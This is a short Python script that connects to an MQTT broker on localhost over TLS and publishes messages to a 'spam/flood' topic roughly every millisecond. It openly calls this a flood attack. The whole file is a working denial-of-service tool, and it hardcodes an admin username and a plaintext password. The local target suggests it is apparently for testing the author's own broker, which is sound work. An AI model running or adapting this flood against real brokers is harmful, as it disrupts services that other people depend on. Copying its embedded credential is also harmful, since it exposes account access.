import paho.mqtt.client as mqtt
import time
import ssl

# --- Configuration ---
BROKER = "localhost"
PORT = 8883
USERNAME = "admin"
PASSWORD = "Is@060106"
CAFILE = "C:/mosquitto_data/ca.crt" # Make sure this path is correct
TOPIC = "spam/flood"
CLIENT_ID = "flood_attacker"

def on_connect(client, userdata, flags, rc):
    if rc == 0:
        print(f"[INFO] Connected to broker as {CLIENT_ID}. Starting flood attack on topic '{TOPIC}'...")
        # Start the publishing loop once connected
        client.loop_start()
        while True:
            try:
                # You can customize the message payload if you want
                payload = f"flood_data_{time.time()}"
                client.publish(TOPIC, payload, qos=0)
                # A small sleep prevents 100% CPU usage, but still sends very fast
                time.sleep(0.001)
            except KeyboardInterrupt:
                print("\n[INFO] Flood attack stopped by user.")
                client.loop_stop()
                client.disconnect()
                break
            except Exception as e:
                print(f"[ERROR] An error occurred: {e}")
                client.loop_stop()
                client.disconnect()
                break
    else:
        print(f"[ERROR] Connection failed with code {rc}")

def main():
    client = mqtt.Client(client_id=CLIENT_ID, protocol=mqtt.MQTTv311)
    client.username_pw_set(USERNAME, PASSWORD)

    try:
        client.tls_set(ca_certs=CAFILE, tls_version=ssl.PROTOCOL_TLS)
    except Exception as e:
        print(f"[WARN] Could not set TLS: {e}. Check your CAFILE path.")
        pass

    client.on_connect = on_connect

    try:
        client.connect(BROKER, PORT, 60)
        client.loop_forever() # loop_forever() handles reconnects and message callbacks
    except Exception as e:
        print(f"[ERROR] Could not connect to broker: {e}")

if __name__ == "__main__":
    main()